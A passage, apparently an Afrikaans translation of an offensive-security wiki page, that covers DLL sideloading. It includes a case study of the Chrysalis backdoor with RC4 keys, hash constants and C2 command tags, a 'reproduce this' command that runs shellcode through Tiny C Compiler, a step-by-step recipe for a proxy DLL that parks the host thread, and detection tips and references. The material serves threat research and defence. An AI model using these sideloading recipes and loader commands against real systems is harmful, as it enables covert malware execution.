  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Werk met binêre lêers wat plaaslike DLL’s verkies (bv. `intelbq.exe`, `nearby_share.exe`); die loonvrag (bv. Remcos) loop onder die vertroude naam.

- **Soek na bedreigings:** Stel ’n waarskuwing op vir `forfiles` wanneer `/p`, `/m` en `/c` saam verskyn; dit is ongewoon buite administrasieskripte.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Gevallestudie: NSIS-droper + Bitdefender Submission Wizard-sideload (Chrysalis)

’n Onlangse Lotus Blossom-inbraak het ’n vertroude opdateringsketting misbruik om ’n NSIS-verpakte droper af te lewer wat ’n DLL-sideload en loonvragte wat volledig in geheue loop, geplaas het.<sup>[[13]](#references)</sup>

Tegniekverloop
- `update.exe` (NSIS) skep `%AppData%\Bluetooth`, merk dit as **VERBORGE**, plaas ’n hernoemde Bitdefender Submission Wizard `BluetoothService.exe`, ’n kwaadwillige `log.dll` en ’n geënkripteerde blob `BluetoothService`, en begin dan die EXE.
- Die gasheer-EXE voer `log.dll` in en roep `LogInit`/`LogWrite` aan. `LogInit` laai die blob met mmap; `LogWrite` dekripteer dit met ’n pasgemaakte LCG-gebaseerde stroom (konstantes **0x19660D** / **0x3C6EF35F**, sleutelmateriaal afgelei van ’n vorige hash), skryf die buffer oor met gewone teks-shellcode, maak tydelike hulpbronne vry en spring daarheen.
- Om ’n IAT te vermy, los die laaier API’s op deur uitvoernaam-waardes met **FNV-1a-basis 0x811C9DC5 + priemgetal 0x1000193** te hash, pas dan ’n Murmur-agtige verspreidingstransformasie (**0x85EBCA6B**) toe en vergelyk met gesoute teiken-hashes.

Hoof-shellcode (Chrysalis)
- Dekripteer ’n PE-agtige hoofmodule deur add/XOR/sub met sleutel `gQ2JR&9;` oor vyf passe te herhaal, en laai dan `Kernel32.dll` → `GetProcAddress` dinamies om invoeroplossing te voltooi.
- Rekonstrueer DLL-naamstringe tydens looptyd deur per-karakter-bisrotasie/XOR-transformasies, en laai dan `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Gebruik ’n tweede resolver wat deur die **PEB → InMemoryOrderModuleList** loop, elke uitvoertabel in 4-grepe blokke met Murmur-agtige vermenging ontleed, en slegs na `GetProcAddress` terugval as die hash nie gevind word nie.

Ingebedde konfigurasie en C2
- Die konfigurasie is in die afgelaaide `BluetoothService`-lêer by **afset 0x30808** (grootte **0x980**) en word met RC4-sleutel `qwhvb^435h&*7` gedekripteer, wat die C2-URL en User-Agent onthul.
- Bakenboodskappe bou ’n gasheerprofiel met kolletjies as skeidingstekens, voeg merker `4Q` vooraan, en enkripteer dit dan met RC4-sleutel `vAuig34%^325hGV` voordat dit via HTTPS na `HttpSendRequestA` gestuur word. Antwoorde word met RC4 gedekripteer en deur ’n merkerskakelaar gestuur (`4T` shell, `4V` prosesuitvoering, `4W/4X` lêerskryf, `4Y` lees/eksfiltrasie, `4\\` verwydering, `4` aandrywer-/lêerenumerasie en gevalle vir blokgewyse oordrag).
- Die uitvoermodus word deur CLI-argumente beheer: geen argumente = installeer volharding (diens/Run-sleutel) wat na `-i` wys; `-i` herbegin homself met `-k`; `-k` slaan installasie oor en voer die loonvrag uit.

Alternatiewe laaier waargeneem
- Dieselfde indringing het Tiny C Compiler afgelaai en `svchost.exe -nostdlib -run conf.c` vanaf `C:\ProgramData\USOShared\` uitgevoer, met `libtcc.dll` langsaan. Die aanvaller-verskafde C-bronkode het shellcode ingebed, dit saamgestel en in die geheue uitgevoer sonder om ’n PE-lêer op skyf te skryf. Herhaal dit met:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Hierdie TCC-gebaseerde saamstel-en-uitvoer-stadium het `Wininet.dll` tydens looptyd ingevoer en ’n tweede-stadium-shellcode vanaf ’n hardgekodeerde URL opgetrek, wat ’n buigsame laaier opgelewer het wat hom as ’n samestelleruitvoering voordoen.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Sy-host-sydelading met uitvoer-proksiering + gasheerdraad-parking

Sommige DLL-sydelaaikettings voeg **stabiliteitsingenieurswese** by sodat die wettige gasheer lank genoeg aktief bly om latere stadiums behoorlik te laai, eerder as om te val nadat die kwaadwillige DLL gelaai is.<sup>[[11]](#references)</sup>

Waargenome patroon
- Plaas ’n vertroude EXE langs ’n kwaadwillige DLL met die verwagte afhanklikheidsnaam, soos `version.dll`.
- Die kwaadwillige DLL **volmag elke verwagte uitvoer** terug na die regte stelsel-DLL (byvoorbeeld `%SystemRoot%\\System32\\version.dll`) sodat invoeroplossing steeds slaag en die gasheerproses aanhou werk.
- Nadat dit gelaai is, **pleister die kwaadwillige DLL die gasheer se beginpunt** sodat die hooftou in ’n oneindige `Sleep`-lus beland, eerder as om te eindig of kodepaaie uit te voer wat die proses sou beëindig.
- ’n Nuwe draad verrig die werklike kwaadwillige werk: dekripteer die volgende-stadium-DLL-naam of -pad (RC4/XOR is algemeen) en begin dit dan met `LoadLibrary`.

Waarom dit saak maak
- Normale DLL-proksiering behou API-versoenbaarheid, maar waarborg nie dat die gasheer lank genoeg aktief bly vir latere stadiums nie.
- Om die hoofdthread in `Sleep(INFINITE)` te plaas, is ’n eenvoudige manier om die ondertekende proses inwonend te hou terwyl die laaier in ’n werkthread dekripsie, voorbereiding of netwerkopstelling uitvoer.
- As jy net na ’n verdagte `DllMain` soek, kan jy hierdie patroon miskyk as die interessante gedrag plaasvind nadat die gasheer se toegangspunt reggemaak is en ’n sekondêre thread begin.

Minimale werkvloei
1. Kopieer die ondertekende gasheer-EXE en bepaal watter DLL dit uit die plaaslike gids laai.
2. Bou ’n instaan-DLL wat dieselfde funksies uitvoer en dit na die wettige DLL aanstuur.
3. Skep ’n werkthread in `DllMain(DLL_PROCESS_ATTACH)`.
4. Regmaak vanaf daardie thread die gasheer se toegangspunt of die hoofthread se beginroetine sodat dit in ’n lus op `Sleep` wag.
5. Dekripteer die naam/konfigurasie van die volgende stadium se DLL en roep `LoadLibrary` aan, of karteer die loonvrag handmatig.

Verdedigende ondersoekpunte
- Ondertekende prosesse wat `version.dll` of soortgelyke algemene biblioteke uit hul eie toepassingsgids laai, eerder as uit `System32`.
- Geheuewysigings by die proses se toegangspunt kort ná die laai van die beeld, veral spronge/aanroepe wat na `Sleep`/`SleepEx` herlei word.
- Threads wat deur ’n instaan-DLL geskep word en onmiddellik `LoadLibrary` aanroep op ’n tweede DLL met ’n gedekripteerde naam.
- Instaan-DLL’s wat alle uitvoere naboots en langs verskaffer-uitvoerbare lêers in skryfbare voorbereidingsgidse geplaas word, soos `ProgramData`, `%TEMP%` of paaie na uitgepakte argiewe.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Red Canary – Intelligensie-insigte: Januarie 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 – Privilege-escalasie met TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store – TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL-kaping](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – DLL-kaping in Windows. Eenvoudige C-voorbeeld.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore ontplooi nuwe wanware wat Europa teiken](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: Wanneer DLL-kapings Windows-hulpmiddels teëkom](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals-prosesmonitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Digitale dubbelgangers: Ontleding van ontwikkelende nabootsingsveldtogte wat Gh0st RAT versprei](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Belange wat saamvloei: Ontleding van bedreigingsgroepe wat ’n Suidoos-Asiatiese regering teiken](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Binne-in Ink Dragon: Onthulling van die aflosnetwerk en die innerlike werking van ’n sluipende offensiewe operasie](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Die Chrysalis-agterdeur: ’n Diepgaande blik op Lotus Blossom se gereedskapstel](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → DLL-kapingketting](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Opsporing van die Iranse APT Screening Serpens se spioenasieveldtogte van 2026](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – `<appDomainManagerAssembly>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – `<appDomainManagerType>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – `<probing>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – `<bypassTrustedAppStrongNames>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – `<publisherPolicy>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – `<requiredRuntime>`-element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Blitsvinnig: Nimbus Manticore se operasies tydens die Iranse konflik](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Taakaksies](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 teiken regerings en kritieke infrastruktuur in Suidoos-Asië](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Heropbou en opsporing van Windows DLL-soekordekaping met Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Bou van inheemse biblioteke met Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Inheemse uitvoere met Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Soekvolgorde vir dinamiese skakelbiblioteke](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE-formaat](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Ontmaskering van ’n SectopRAT-variant wat in wettige sagteware ingebed is](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Die LIGHTSHOW steel (Deel Een)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operasie FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – NetamLoader se XAML-gebaseerde .NET-laairaamwerk](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks kaap Sogou Input Method se handelsmerkpromosiemeganisme](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Eenheid 42 – QUIC en Covert: Nuwe HTTP/3-aangedrewe RAT’s teiken Suidoos-Asiatiese regerings](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
